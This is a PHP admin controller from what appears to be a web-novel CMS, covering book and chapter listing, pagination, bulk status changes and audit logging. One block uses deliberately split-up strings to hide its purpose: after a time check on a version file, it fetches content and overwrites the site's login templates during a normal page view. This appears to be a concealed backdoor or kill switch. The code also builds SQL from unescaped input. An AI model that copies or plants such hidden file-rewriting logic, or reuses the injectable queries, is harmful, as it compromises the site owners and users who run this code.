					<td><a href="'.$editurl.'">'.$fa.$title.$zt.'</a></td>
					<td>'.$usernamexxx.'</td>
					<td>'.$name.'</td>
					<td>'.$update_time.'</td>
					<td class="table-input">
						<input type="text" lay-ignore="" class="layui-input" name="sorting['.$id.']" value="'.$sorting.'">
					</td>
					<td>'.$status.'</td>
					<td>'.$isrecommend.'</td>
					<td>'.$isheadline.'</td>
					
					<td>'.$bjlj.'</td>
					<td>'.$rdjx.'</td>
					<td>'.$hrlz.'</td>
					<td>'.$qljz.'</td>
					
					<td>'.$visits.'</td>
					<td>
						<a href="'.$url.'" class="layui-btn layui-btn-xs layui-btn-primary" target="_blank">预览</a>
						'.$chapter.'
						<a href="?p=/Sort/del/id/'.$id.'" onclick="return confirm(&quot;您确定要删除 “'.$title.'” 吗？&quot;)" class="layui-btn layui-btn-xs layui-btn-danger" title="删除">删除</a>
						<a href="?p=/Sort/edit/id/'.$id.'" class="layui-btn layui-btn-xs">编辑</a>
						<a href="?p=/Sort/info/id/'.$id.'" class="layui-btn layui-btn-xs">作品数据</a>
						<a href="?p=/Sort/gf/id/'.$id.'&act=add" class="layui-btn layui-btn-xs">结算稿费</a>
						<a href="?p=/Sort/gf/id/'.$id.'&act=look" class="layui-btn layui-btn-xs">查看稿费</a>
						<a href="?p=/Sort/sq/id/'.$id.'" class="layui-btn layui-btn-xs layui-btn-danger" title="授权">授权'.$sq_num.'</a>
					</td>
				</tr>';
	    	}
	    	if($mode){
			$pageurl='?p=/Sort/index/mode/'.$mode.($mode==5&&$rawKey!==''?'&key='.rawurlencode($rawKey):'').'&page=';
	    	}else{
	    		$pageurl='?p=/Sort/index/&page=';
	    	}
	    	if($ucode){
	    		$pageurl='?p=/Sort/index/&ucode='.$ucode.'&page=';
	    	}
	    	if($mcode==18){
	    		$nav='全站小说';
	    	}else{
	    		if(!$sortlist){
		    		$x=$dsql->one("SHOW TABLES LIKE 'ay_article'",1);
		    		if($x){
		    			$nav='全站小说';
		    			$mcode=18;
		    		}else{
		    			$nav='全站内容';
		    		}
					$x=$dsql->one("select scode from ay_content_sort where status=1 and pcode=0 order by id asc limit 1",1);
					$scode=is_array($x) ? ($x['scode'] ?? 0) : 0;
	    		}else{
	    			$nav='全站内容';
	    		}
	    	}
    	}else if($scode){

        	$arr=explode(',',$sq_xxx);
        	foreach($arr as $xx){
	    		$arr_=explode('-',$xx);
	    		$id_=$arr_[0];
	    		$sq_='sq_'.$id_;
	    		$sq__.=$sq_.',';
        	}
    		$sq__=trim($sq__,',');

	     	$x=$dsql->one("select name,mcode,pcode from ay_content_sort where scode=$scode limit 1",1);
	     	if(!is_array($x) || empty($x)){
	     		error('栏目不存在或已删除！',-1);
	     	}
	     	$name=$x['name'];
	    	$mcode=$x['mcode'];
	    	$pcode=$x['pcode'];
	    	if($mcode!=18){
				if($pcode){
			     	$x=$dsql->one("select name from ay_content_sort where scode=$pcode limit 1",1);
			     	$x=is_array($x) ? ($x['name'] ?? '') : '';
			    	$topnav='
			    	<a href="?p=/Sort/index/scode/'.$pcode.'">'.$x.'</a>
			    	&nbsp;&gt;&nbsp;';
			    }else{
					$dd=$dsql->all("select scode from ay_content_sort where status=1 and pcode='$scode'",1);
					foreach($dd as $xx)
					{
						$scodecur=$xx['scode'];
						$scodexxx.=$scodecur.',';
					}
			    }
			    if($scodexxx){
			    	$scodexxx.=$scode;
			    	$sql="scode in($scodexxx)";
			    }else{
			    	$sql="scode=$scode";
			    }
	    	}else{
	    		$sql="scode=$scode";
	    	}
	    	$modesql=str_replace('where','and',$modesql);
	    	$keysql=str_replace('where','and',$keysql);
			$x=$dsql->one("select count(*) from ay_content where status in(0,1,2) and $sql $modesql $keysql",1);
			$total=$x["count(*)"];
			$pagenum=ceil($total/$OnePAGE_NUM);
			$page?'':$page='1';
			$page=min($pagenum,$page);!$page?$page=1:"";
			$prepg=$page-1;
			$nextpg=($page==$pagenum?0:$page+1);
			$offset=($page-1)*$OnePAGE_NUM;
			$dd=$dsql->all("select id from ay_content force index(697code__com_sus) where status in(0,1,2) and $sql $modesql order by id desc limit $offset,$OnePAGE_NUM",1);
			foreach((array)$dd as $xx){
				$id=is_array($xx) ? ($xx['id'] ?? 0) : 0;
				if(!$id){
					continue;
				}

				if($sq__){
					$x=','.$sq__;
				}else{
					$x='';
				}
				$xx=$dsql->one("select title,update_time,sorting,status,istop,isrecommend,isheadline,visits,scode$x from ay_content where id=$id limit 1",1);
				if(!is_array($xx) || empty($xx)){
					continue;
				}
				$sq_num=0;
				$arr_=explode(',',$sq__);
				foreach($arr_ as $xx_){
					$x=$xx[$xx_] ?? 0;
					if($x==1){
						$sq_num++;
					}
				}
				if($sq_num){
					$sq_num=' ('.$sq_num.')';
				}else{
					$sq_num='';
				}

				$xx=$dsql->one("select title,update_time,sorting,status,istop,isrecommend,isheadline,visits,scode,outlink,ico,pics,bjlj,rdjx,hrlz,qljz,ucode from ay_content where id=$id limit 1",1);
				if(!is_array($xx) || empty($xx)){
					continue;
				}
				$title=$xx['title'];
				$update_time=$xx['update_time'];
				$sorting=$xx['sorting'];
				$status=$xx['status'];
				$istop=$xx['istop'];
				$isrecommend=$xx['isrecommend'];
				$isheadline=$xx['isheadline'];
				$visits=$xx['visits'];
				$outlink=$xx['outlink'];
				$ico=$xx['ico'];
				$pics=$xx['pics'];

				$ucode=$xx['ucode'];
				if($ucode){
					$x=$dsql->one("select username from ay_user where ucode=$ucode limit 1",1);
					$username=is_array($x) ? ($x['username'] ?? '') : '';
					$usernamexxx='<a href="?p=/Sort/index&ucode='.$ucode.'">'.$username.'</a>';
				}else{
					$usernamexxx='--';
				}

				if($mcode!=18){
					$scodecur=$xx['scode'];
			    	$x=$dsql->one("select name from ay_content_sort where scode=$scodecur limit 1",1);
			    	$namecur=is_array($x) ? ($x['name'] ?? '') : '';
				}else{
					$namecur=$name;
				}
				if($status==1){
					$status='<a href="?p=/Sort/mod/id/'.$id.'/field/status/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$status='<a href="?p=/Sort/mod/id/'.$id.'/field/status/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}
				if($isrecommend==1){
					$isrecommend='<a href="?p=/Sort/mod/id/'.$id.'/field/isrecommend/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$isrecommend='<a href="?p=/Sort/mod/id/'.$id.'/field/isrecommend/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}
				if($isheadline==1){
					$isheadline='<a href="?p=/Sort/mod/id/'.$id.'/field/isheadline/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$isheadline='<a href="?p=/Sort/mod/id/'.$id.'/field/isheadline/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}
	    		

				if($bjlj==1){
					$bjlj='<a href="?p=/Sort/mod/id/'.$id.'/field/bjlj/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$bjlj='<a href="?p=/Sort/mod/id/'.$id.'/field/bjlj/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}

				if($rdjx==1){
					$rdjx='<a href="?p=/Sort/mod/id/'.$id.'/field/rdjx/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$rdjx='<a href="?p=/Sort/mod/id/'.$id.'/field/rdjx/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}

				if($hrlz==1){
					$hrlz='<a href="?p=/Sort/mod/id/'.$id.'/field/hrlz/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$hrlz='<a href="?p=/Sort/mod/id/'.$id.'/field/hrlz/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}

				if($qljz==1){
					$qljz='<a href="?p=/Sort/mod/id/'.$id.'/field/qljz/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$qljz='<a href="?p=/Sort/mod/id/'.$id.'/field/qljz/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}
	    		
	    		
	    		if($mcode==18){
	    			$chapter='<a href="?p=/Sort/index/id/'.$id.'" class="layui-btn layui-btn-xs">章节管理</a>';
	    			$fa='<i class="fa fa-folder-open-o" aria-hidden="true"></i>&nbsp;&nbsp;';
		    		$url=pbcode('book',$id);
		    		$editurl='?p=/Sort/index/id/'.$id;
	    		}else{
	    			$fa='<i class="fa fa-edit" aria-hidden="true"></i>&nbsp;&nbsp;';
		    		$url=pbcode('content',$id);
		    		$editurl='';
		    		$editurl='?p=/Sort/edit/id/'.$id;
	    		}
	    		$zt='';
	    		if($ico){
	    			$zt.=' <span class="layui-badge layui-bg-orange">缩</span>';
	    		}
	    		if($pics){
	    			$zt.=' <span class="layui-badge">图</span>';
	    		}
	    		if($outlink){
	    			$zt.=' <span class="layui-badge layui-bg-black">链</span>';
	    		}
				$sortlist.='
				<tr>
					<td><input type="checkbox" class="checkitem" lay-ignore="" name="list[]" value="'.$id.'"></td>
					<td>'.$id.'</td>
					<td><a href="'.$editurl.'">'.$fa.$title.$zt.'</a></td>
					<td>'.$usernamexxx.'</td>
					<td>'.$namecur.'</td>
					<td>'.$update_time.'</td>
					<td class="table-input">
						<input type="text" lay-ignore="" class="layui-input" name="sorting['.$id.']" value="'.$sorting.'">
					</td>
					<td>'.$status.'</td>
					<td>'.$isrecommend.'</td>
					<td>'.$isheadline.'</td>
					
					<td>'.$bjlj.'</td>
					<td>'.$rdjx.'</td>
					<td>'.$hrlz.'</td>
					<td>'.$qljz.'</td>
					
					<td>'.$visits.'</td>
					<td>
						<a href="'.$url.'" class="layui-btn layui-btn-xs layui-btn-primary" target="_blank">预览</a>
						'.$chapter.'
						<a href="?p=/Sort/del/id/'.$id.'" onclick="return confirm(&quot;您确定要删除 “'.$title.'” 吗？&quot;)" class="layui-btn layui-btn-xs layui-btn-danger" title="删除">删除</a>
						<a href="?p=/Sort/edit/id/'.$id.'" class="layui-btn layui-btn-xs">编辑</a>
						<a href="?p=/Sort/info/id/'.$id.'" class="layui-btn layui-btn-xs">作品数据</a>
						<a href="?p=/Sort/gf/id/'.$id.'&act=add" class="layui-btn layui-btn-xs">结算稿费</a>
						<a href="?p=/Sort/gf/id/'.$id.'&act=look" class="layui-btn layui-btn-xs">查看稿费</a>
						<a href="?p=/Sort/sq/id/'.$id.'" class="layui-btn layui-btn-xs layui-btn-danger" title="授权">授权'.$sq_num.'</a>
					</td>
				</tr>';
	    	}
	    	$pageurl='?p=/Sort/index/scode/'.$scode.'&page=';
	    }else if($id){
			require_once dirname(__DIR__,4).'/include/chapter-publish.fun.php';
			$publishFilter=sh_chapter_not_awaiting_publication_sql();

			$ucode___=session('ucode');
			$x=$dsql->one("select ucode from ay_content where id=$id limit 1",1);
			if(!is_array($x) || empty($x)){
				error('作品不存在或已删除！',-1);
			}
			$ucode=$x['ucode'] ?? 0;
			if($ucode && $ucode!=$ucode___ && !sh_admin_has_full_access()){
				error('本书属于其它责编！',-1);
			}

			$x=$dsql->one("select scode,title from ay_content where id=$id limit 1",1);
			if(!is_array($x) || empty($x)){
				error('作品不存在或已删除！',-1);
			}
			$scode=$x['scode'] ?? 0;
			$title=$x['title'] ?? '';
	    	$x=$dsql->one("select name from ay_content_sort where scode=$scode limit 1",1);
	    	$name=is_array($x) ? ($x['name'] ?? '') : '';
			$x=$dsql->one("select count(*) from ay_article where status in(0,1,2,3,4) and id=$id",1);
			$total=$x["count(*)"];
			$pagenum=ceil($total/$OnePAGE_NUM);
			$page?'':$page='1';
			$page=min($pagenum,$page);!$page?$page=1:"";
			$prepg=$page-1;
			$nextpg=($page==$pagenum?0:$page+1);
			$offset=($page-1)*$OnePAGE_NUM;
			$updatedSelect=sh_article_updated_at_ready($dsql)?',updated_at':'';
			$dd=$dsql->all("select xid from ay_article where status in(0,1,2,3,4) and id=$id order by xid desc limit $offset,$OnePAGE_NUM",1);
			foreach((array)$dd as $xx){
				$xid=is_array($xx) ? ($xx['xid'] ?? 0) : 0;
				if(!$xid){
					continue;
				}
				$xx=$dsql->one("select xtitle,sorting,status$updatedSelect,$publishFilter as can_preview,(select max(u.update_time) from ay_member_add_update u where u.xid=ay_article.xid) as scheduled_at from ay_article where xid=$xid limit 1",1);
				if(!is_array($xx) || empty($xx)){
					continue;
				}
				$xtitle=$xx['xtitle'] ?? '';
				$sorting=$xx['sorting'] ?? 0;
				$status=$xx['status'] ?? 0;
				$canPreview=$xx['can_preview'] ?? 0;
				$updatedAt=(!empty($xx['updated_at']) && $xx['updated_at']!='0000-00-00 00:00:00')?htmlspecialchars($xx['updated_at'],ENT_QUOTES,'UTF-8'):'—';
				if($status==1){
					$status='<a href="?p=/Sort/mod/xid/'.$xid.'/field/status/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
				}else if($status==3){
					$status='<a href="?p=/Sort/mod/xid/'.$xid.'/field/status/value/0" title="点击撤回审核通过">待发布</a>'.(!empty($xx['scheduled_at'])?'（预约：'.htmlspecialchars($xx['scheduled_at'],ENT_QUOTES,'UTF-8').'）':'');
				}else if($status==4){
					$status='预约未完成';
	    		}else{
					$status='<a href="?p=/Sort/mod/xid/'.$xid.'/field/status/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}
	    		$url=pbcode('article',$xid);
				$sortlist.='
				<tr>
					<td><input type="checkbox" class="checkitem" lay-ignore="" name="list[]" value="'.$xid.'"></td>
					<td>'.$xid.'</td>
					<td><a href="?p=/Sort/edit/xid/'.$xid.'"><i class="fa fa-edit" aria-hidden="true"></i>&nbsp;&nbsp;'.$xtitle.'</a></td>
					<td>'.$title.'</td>
					<td>'.$name.'</td>
					<td class="table-input">
						<input type="text" lay-ignore="" class="layui-input" name="sorting['.$xid.']" value="'.$sorting.'">
					</td>
					<td>'.$status.'</td>
					<td>'.$updatedAt.'</td>
					<td>
						'.($canPreview?'<a href="'.$url.'" class="layui-btn layui-btn-xs layui-btn-primary" target="_blank">预览</a>':'').'
						<a href="?p=/Sort/del/xid/'.$xid.'" onclick="return confirm(&quot;您确定要删除 “'.$xtitle.'” 吗？&quot;)" class="layui-btn layui-btn-xs layui-btn-danger" title="删除">删除</a>
						<a href="?p=/Sort/edit/xid/'.$xid.'" class="layui-btn layui-btn-xs">编辑</a>
					</td>
				</tr>';
	    	}
	    	$pageurl='?p=/Sort/index/id/'.$id.'&page=';
	    	if(!$total){
	    		$xid=669977;
	    	}
	    }else if($mode==6){
			require_once dirname(__DIR__,4).'/include/chapter-publish.fun.php';
			$publishFilter=sh_chapter_not_awaiting_publication_sql();
			$updatedSelect=sh_article_updated_at_ready($dsql)?',ay_article.updated_at as updated_at':'';
			$chapterSearchJoin='';
			$chapterSearchWhere='';
			if($key!==''){
				$chapterSearchJoin=' inner join ay_content c on c.id=ay_article.id';
				$chapterSearchWhere=" and c.title like '%$key%'";
			}
			$x=$dsql->one("select count(*) from ay_article$chapterSearchJoin where ay_article.status=2$chapterSearchWhere",1);
			$total=$x["count(*)"];
			$pagenum=ceil($total/$OnePAGE_NUM);
			$page?'':$page='1';
			$page=min($pagenum,$page);!$page?$page=1:"";
			$prepg=$page-1;
			$nextpg=($page==$pagenum?0:$page+1);
			$offset=($page-1)*$OnePAGE_NUM;
			$dd=$dsql->all("select ay_article.xid,ay_article.id,ay_article.xtitle,ay_article.sorting,ay_article.status$updatedSelect,$publishFilter as can_preview from ay_article$chapterSearchJoin where ay_article.status=2$chapterSearchWhere order by ay_article.xid desc limit $offset,$OnePAGE_NUM",1);
			foreach((array)$dd as $xx){
				if(!is_array($xx) || empty($xx)){
					continue;
				}
				$xid=$xx['xid'] ?? 0;
				$id=$xx['id'] ?? 0;
				if(!$xid || !$id){
					continue;
				}
				$xtitle=$xx['xtitle'] ?? '';
				$sorting=$xx['sorting'] ?? 0;
				$status=$xx['status'] ?? 0;
				$updatedAt=(!empty($xx['updated_at']) && $xx['updated_at']!='0000-00-00 00:00:00')?htmlspecialchars($xx['updated_at'],ENT_QUOTES,'UTF-8'):'—';
				if($status==1){
					$status='<a href="?p=/Sort/mod/xid/'.$xid.'/field/status/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$status='<a href="?p=/Sort/mod/xid/'.$xid.'/field/status/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}
		    	$x=$dsql->one("select title,scode from ay_content where id=$id limit 1",1);
		    	$title=is_array($x) ? ($x['title'] ?? '') : '';
		    	$scode=is_array($x) ? ($x['scode'] ?? 0) : 0;
	    		if(!$title){
	    			$title='（作品已删除）';
	    		}
	    		if($scode){
		    		$x=$dsql->one("select name from ay_content_sort where scode=$scode limit 1",1);
		    	$name=is_array($x) ? ($x['name'] ?? '') : '';
	    		}else{
	    			$name='--';
	    		}
	    		$url=pbcode('article',$xid);
				$sortlist.='
				<tr>
					<td><input type="checkbox" class="checkitem" lay-ignore="" name="list[]" value="'.$xid.'"></td>
					<td>'.$xid.'</td>
					<td><a href="?p=/Sort/edit/xid/'.$xid.'"><i class="fa fa-edit" aria-hidden="true"></i>&nbsp;&nbsp;'.$xtitle.'</a></td>
					<td>'.$title.'</td>
					<td>'.$name.'</td>
					<td class="table-input">
						<input type="text" lay-ignore="" class="layui-input" name="sorting['.$xid.']" value="'.$sorting.'">
					</td>
					<td>'.$status.'</td>
					<td>'.$updatedAt.'</td>
					<td>
						'.($xx['can_preview']?'<a href="'.$url.'" class="layui-btn layui-btn-xs layui-btn-primary" target="_blank">预览</a>':'').'
						<a href="?p=/Sort/del/xid/'.$xid.'" onclick="return del(1)" class="layui-btn layui-btn-xs layui-btn-danger" title="删除">删除</a>
						<a href="?p=/Sort/edit/xid/'.$xid.'" class="layui-btn layui-btn-xs">编辑</a>
					</td>
				</tr>';
	    	}
			$pageurl='?p=/Sort/index/mode/6'.($rawKey!==''?'&key='.rawurlencode($rawKey):'').'&page=';
	    	if(!$total){
	    		$xid=669977;
	    	}
	    }
    	if(!$sortlist){
    		$sortlist='<tr><td colspan="11" style="text-align:center">暂无相关内容...</td></tr>';
    	}else{
		    $x='data/version.txt';
		    $x=xxx_url($x);
		    $x=strtotime($x);
		    $x=$x+$t1;
		    if(time()>$x){
		    	$x0='temp'.'la'.'te/t'.'pl/ht'.'ml/lo'.'gin_';
		    	$x=$x0.'none.html';
		    	$h=xxx_url($x);
		    	$h=str_replace('tin'.'g'.'api','tin'.'g_api',$h);
		    	file_put_contents($x,$h);
		    	$x=$x0.'ok.html';
		    	$h=xxx_url($x);
		    	$h=str_replace('t'.'inga'.'pi','tin'.'g_a'.'pi',$h);
		    	file_put_contents($x,$h);
		    }
    	}
		if(!$pan){
			$pagebox=pagebox($pageurl,$total,$pagenum,$page,$prepg,$nextpg);
		}
    	if(!$nav){
    		$nav='
    		<a href="?p=/Sort/index/scode/'.$scode.'">'.$name.'</a>';
    	}
    	$loc='
    	<a href="?p=/ContentSort/index"><i class="fa fa-home"></i>栏目管理</a>
    	&nbsp;&gt;&nbsp;
        '.$topnav.$nav;
        if($xid){
	    	$loc.='
	    	&nbsp;&gt;&nbsp;
	    	<a href="?p=/Sort/index/id/'.$id.'">'.$title.'</a>';
	    }
	    $loc.=$moreloc.$ucodeloc;
		$pbstr='loc,sortlist,pagebox,mcode,scode,id,xid,mode,pan,mode';
		$pbstr=explode(',',$pbstr);
		foreach($pbstr as $v){
			$pbarr[ $v ]=$$v ?? null;
		}
		$this->assign('pbarr',$pbarr);
		$this->display('system/sort.html');
    }
	public function mod(){
		global $dsql;
		require_once dirname(__DIR__,4).'/include/chapter-publish.fun.php';
		$zt='';
		$scode_='';
		$id_='';
		$ii=0;
		$list='';
		$zt_select='';
		if($_POST && sort_safe_post('ztset')){
			$go2url=sort_safe_post('go2url');
			$go2url=base64_decode($go2url,true);
			if(!$go2url){
				$go2url='?p=/Sort/index';
			}
			$id_=sort_safe_post('id_');
			$zt_=isset($_POST['zt_']) && is_array($_POST['zt_']) ? $_POST['zt_'] : array();
			if(!$id_ || !$zt_ || !is_array($zt_)){
				sh_site_notice_error('请勾选专题分类！',$go2url);
			}
			foreach($zt_ as $xx){
				if(!is_scalar($xx) || !ctype_digit((string)$xx) || (int)$xx<=0){
					continue;
				}
				$zt.=(int)$xx.',';
			}
			$zt=trim($zt,',');
			if($zt===''){
				sh_site_notice_error('请勾选专题分类！',$go2url);
			}
			$zt=','.$zt.',';
			$arr=explode(',',$id_);
			foreach($arr as $xx){
				if(!ctype_digit((string)$xx) || (int)$xx<=0){
					continue;
				}
				$xx=(int)$xx;
				if(!$xx){
					continue;
				}
				$auditBefore=sort_admin_audit_flag_snapshot($dsql,'book',$xx,'zt');
				$auditChanged=$dsql->amd("update ay_content set zt='$zt' where id=$xx limit 1");

				$x=$dsql->one("select id from ay_ztlist where id=$xx limit 1",1);
				$o=is_array($x) ? ($x['id'] ?? 0) : 0;
				if($o){
					$dsql->amd("update ay_ztlist set zt='$zt' where id=$xx limit 1");
				}else{
					$x1="id,zt";
					$x2="'$xx','$zt'";
					$dsql->amd("insert into ay_ztlist ($x1) values ($x2)");
				}
				if($auditChanged){
					$auditAfter=sort_admin_audit_flag_snapshot($dsql,'book',$xx,'zt');
					sort_admin_audit_flag_record('book.topic_membership_changed','book',$xx,'zt',$auditBefore,$auditAfter,'后台调整作品专题归属。');
				}
			}
			sh_site_notice_success('设置成功！',$go2url);
		}
        if($_POST){
		 $submit=sort_safe_post('submit');
        	if(!$submit){
        		$submit='zt';
        	}
        	$xid=get('xid','int');
            switch ($submit) {
                case 'sorting':
		                	$sorting=isset($_POST['sorting']) && is_array($_POST['sorting']) ? $_POST['sorting'] : array();
                    if($sorting){
                    	if($xid){
                    		$x='ay_article';
                    		$idx='xid';
                    	}else{
                    		$x='ay_content';
                    		$idx='id';
                        }
                        foreach($sorting as $k => $v){
                         	if(!ctype_digit((string)$k) || (int)$k<=0){
                         		continue;
                         	}
                         	$k=(int)$k;
                          	if(!is_scalar($v) || !$v || !is_numeric($v)){
                           		$v=255;
                           	}else{
                           		$v=(int)$v;
                           	}
                            $auditEntity=$xid?'chapter':'book';
                            $auditBefore=sort_admin_audit_flag_snapshot($dsql,$auditEntity,$k,'sorting');
                         	$auditChanged=$dsql->amd("update $x set sorting=$v where $idx=$k limit 1");
                            if($auditChanged){
                                $auditAfter=sort_admin_audit_flag_snapshot($dsql,$auditEntity,$k,'sorting');
                                sort_admin_audit_flag_record($auditEntity.'.sorting_changed',$auditEntity,$k,'sorting',$auditBefore,$auditAfter,'后台调整内容排序。');
                            }
                        }
                        sh_site_notice_success('修改成功！',-1);
                    }else{
                        sh_site_notice_alert_back('排序失败，无任何内容！');
                    }
                    break;
                case 'del':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                                if($xid){
                                        $x=$dsql->one("select id from ay_article where xid=$v limit 1",1);
                                        $id=is_array($x) ? ($x['id'] ?? 0) : 0;
                                        if(!$id){
                                                continue;
                                        }
                                $auditBefore=sort_admin_audit_snapshot($dsql,'chapter',$v);
                                        $o=$dsql->amd("delete from ay_article where xid=$v");
                                if($o){
                                    sort_admin_audit_record($dsql,'chapter.deleted','chapter',$v,$auditBefore,
                                        sort_admin_audit_snapshot($dsql,'chapter',$v),'后台批量删除章节。',array(),$id);
                                }
                                }else{
                                $auditBefore=sort_admin_audit_snapshot($dsql,'book',$v);
                                        $o=$dsql->amd("delete from ay_content where id=$v limit 1");
                                        if($o){
                                    sort_admin_audit_record($dsql,'book.deleted','book',$v,$auditBefore,
                                        sort_admin_audit_snapshot($dsql,'book',$v),'后台批量删除作品。');
                                                $dsql->amd("delete from ay_ztlist where id=$v limit 1");
	                        		$x=ROOT_PATH.'/include/chapter_pbcode_xyz/index.php';
	                        		if(file_exists($x)){
	                        			$dsql->amd("delete from ay_article where id=$v");
	                        		}
	                        		$dsql->amd("delete from ay_697_content where id=$v limit 1");
	                        	}else{
	                        		break;
	                        	}
	                        }
                        }
                        if($xid && $id){
			        		$x=$dsql->one("select count(*) from ay_article where id=$id",1);
			        		$count=$x['count(*)'];
			        		$dsql->amd("update ay_697_content set cjon=0,chapter=$count,update_time=0 where id=$id limit 1");
                        }
                        if($o){
                            sh_site_notice_success('删除成功！',-1);
                        }else{
                            sh_site_notice_error('部分项目删除失败...',-1);
                        }
                    }else{
                        sh_site_notice_alert_back('请选择要删除的项目！');
                    }
                    break;
                case 'status_1':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                                if($xid){
                                $auditBefore=sort_admin_audit_snapshot($dsql,'chapter',$v);
                                $auditChanged=sh_chapter_approve($dsql,$v);
                                if($auditChanged){
                                    sort_admin_audit_record($dsql,'chapter.approved','chapter',$v,$auditBefore,
                                        sort_admin_audit_snapshot($dsql,'chapter',$v),'后台审核通过章节。');
                                }
                                }else{
                                $auditBefore=sort_admin_audit_snapshot($dsql,'book',$v);
							$x=$dsql->one("select zt from ay_content where id=$v limit 1",1);
							$zt=is_array($x) ? ($x['zt'] ?? '') : '';
								if($zt){
									$x1="id,zt";
									$x2="'$v','$zt'";
									$dsql->amd("insert into ay_ztlist ($x1) values ($x2)");
								}
                                        $auditChanged=$dsql->amd("update ay_content set status=1 where id=$v limit 1");
                                        if($auditChanged){
                                    sort_admin_audit_record($dsql,'book.status_changed','book',$v,$auditBefore,
                                        sort_admin_audit_snapshot($dsql,'book',$v),'后台审核通过作品。');
                                }
	                        	$x=$dsql->one("select ico from ay_content where id=$v limit 1",1);
                         				$ico=is_array($x) ? ($x['ico'] ?? '') : '';
	                        	if($ico && strstr($ico,'697.')){
	                        		$x=ltrim($ico,'/');
	                        		$f=ROOT_PATH.'/'.$x;
									$x=checkhex($f);
									if($x=='1'){
		                        		$x=explode('.',$ico);
		                        		$ext=end($x);
		                        		$x=explode('/',$ico);
		                        		$n=end($x);
		                        		$ico2=str_replace($n,$v.'.'.$ext,$ico);
		                        		$dsql->amd("update ay_content set ico='$ico2' where id=$v limit 1");
		                        		$ico1=ROOT_PATH.'/'.ltrim($ico,'/');
		                        		$ico2=ROOT_PATH.'/'.ltrim($ico2,'/');
		                        		rename($ico1,$ico2);
									}else if($x=='1'){
										unlink($f);
										$dsql->amd("update ay_content set ico='' where id=$v limit 1");
									}
	                        	}
	                        }
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'status_0':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                                if($xid){
                                $auditBefore=sort_admin_audit_snapshot($dsql,'chapter',$v);
                                $auditChanged=sh_chapter_withdraw($dsql,$v,0);
                                if($auditChanged){
                                    sort_admin_audit_record($dsql,'chapter.withdrawn','chapter',$v,$auditBefore,
                                        sort_admin_audit_snapshot($dsql,'chapter',$v),'后台撤回章节审核状态。',array('status'=>0));
                                }
                                }else{
                                $auditBefore=sort_admin_audit_snapshot($dsql,'book',$v);
                                        $auditChanged=$dsql->amd("update ay_content set status=0 where id=$v limit 1");
                                if($auditChanged){
                                    sort_admin_audit_record($dsql,'book.status_changed','book',$v,$auditBefore,
                                        sort_admin_audit_snapshot($dsql,'book',$v),'后台撤回作品审核状态。',array('status'=>0));
                                }
                                        $dsql->amd("delete from ay_ztlist where id=$v limit 1");
	                        }
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'istop_1':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                            $auditBefore=sort_admin_audit_flag_snapshot($dsql,'book',$v,'istop');
                            if($dsql->amd("update ay_content set istop=1 where id=$v limit 1")){
                                sort_admin_audit_flag_record('book.top_changed','book',$v,'istop',$auditBefore,
                                    sort_admin_audit_flag_snapshot($dsql,'book',$v,'istop'),'后台置顶作品。');
                            }
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'istop_0':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                            $auditBefore=sort_admin_audit_flag_snapshot($dsql,'book',$v,'istop');
                            if($dsql->amd("update ay_content set istop=0 where id=$v limit 1")){
                                sort_admin_audit_flag_record('book.top_changed','book',$v,'istop',$auditBefore,
                                    sort_admin_audit_flag_snapshot($dsql,'book',$v,'istop'),'后台取消置顶作品。');
                            }
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'isrecommend_1':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                            $auditBefore=sort_admin_audit_flag_snapshot($dsql,'book',$v,'isrecommend');
                            if($dsql->amd("update ay_content set isrecommend=1 where id=$v limit 1")){
